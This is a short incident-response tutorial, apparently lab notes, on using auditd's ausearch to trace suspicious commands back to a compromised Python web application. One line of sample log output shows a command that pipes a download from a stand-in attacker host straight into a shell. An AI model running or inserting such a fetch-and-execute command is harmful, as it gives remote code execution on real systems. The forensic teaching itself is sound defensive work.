# Process Tree Analysis - Building Attack Chains

## Why Process Trees Matter

Understand the ORIGIN of suspicious processes:

```
whoami (suspicious command)
  ↑ parent PID
/bin/sh (shell script?)
  ↑ parent PID
/opt/mywebapp/app.py (web application)
  ↑ parent PID  
ORIGIN: Web app was compromised!
```

## Auditd Commands

### Find Suspicious Process
```bash
ausearch -i -x whoami
# Result: ppid=3905 pid=3907
```

### Get Parent
```bash
ausearch -i --pid 3905
# Result: /bin/sh -c whoami
# ppid=3898
```

### Get Grandparent
```bash
ausearch -i --pid 3898
# Result: /usr/bin/python3 /opt/mywebapp/app.py
# ppid=1 (system)
```

### Get All Children
```bash
ausearch -i --ppid 3898 | grep proctitle
# Results:
# /bin/sh -c whoami
# /bin/sh -c ls -la
# /bin/sh -c curl http://attacker.thm | sh
```

## Real Example

```bash
# 1. Find discovery command
ausearch -i -x whoami

# 2. Trace back to origin
ausearch -i --pid [parent]
ausearch -i --pid [grandparent]

# 3. Confirm compromise
# = Web service as origin
# = BREACH CONFIRMED

# 4. Find all malicious actions
ausearch -i --ppid [web-service-pid]
# = Find ALL commands run by attacker
```

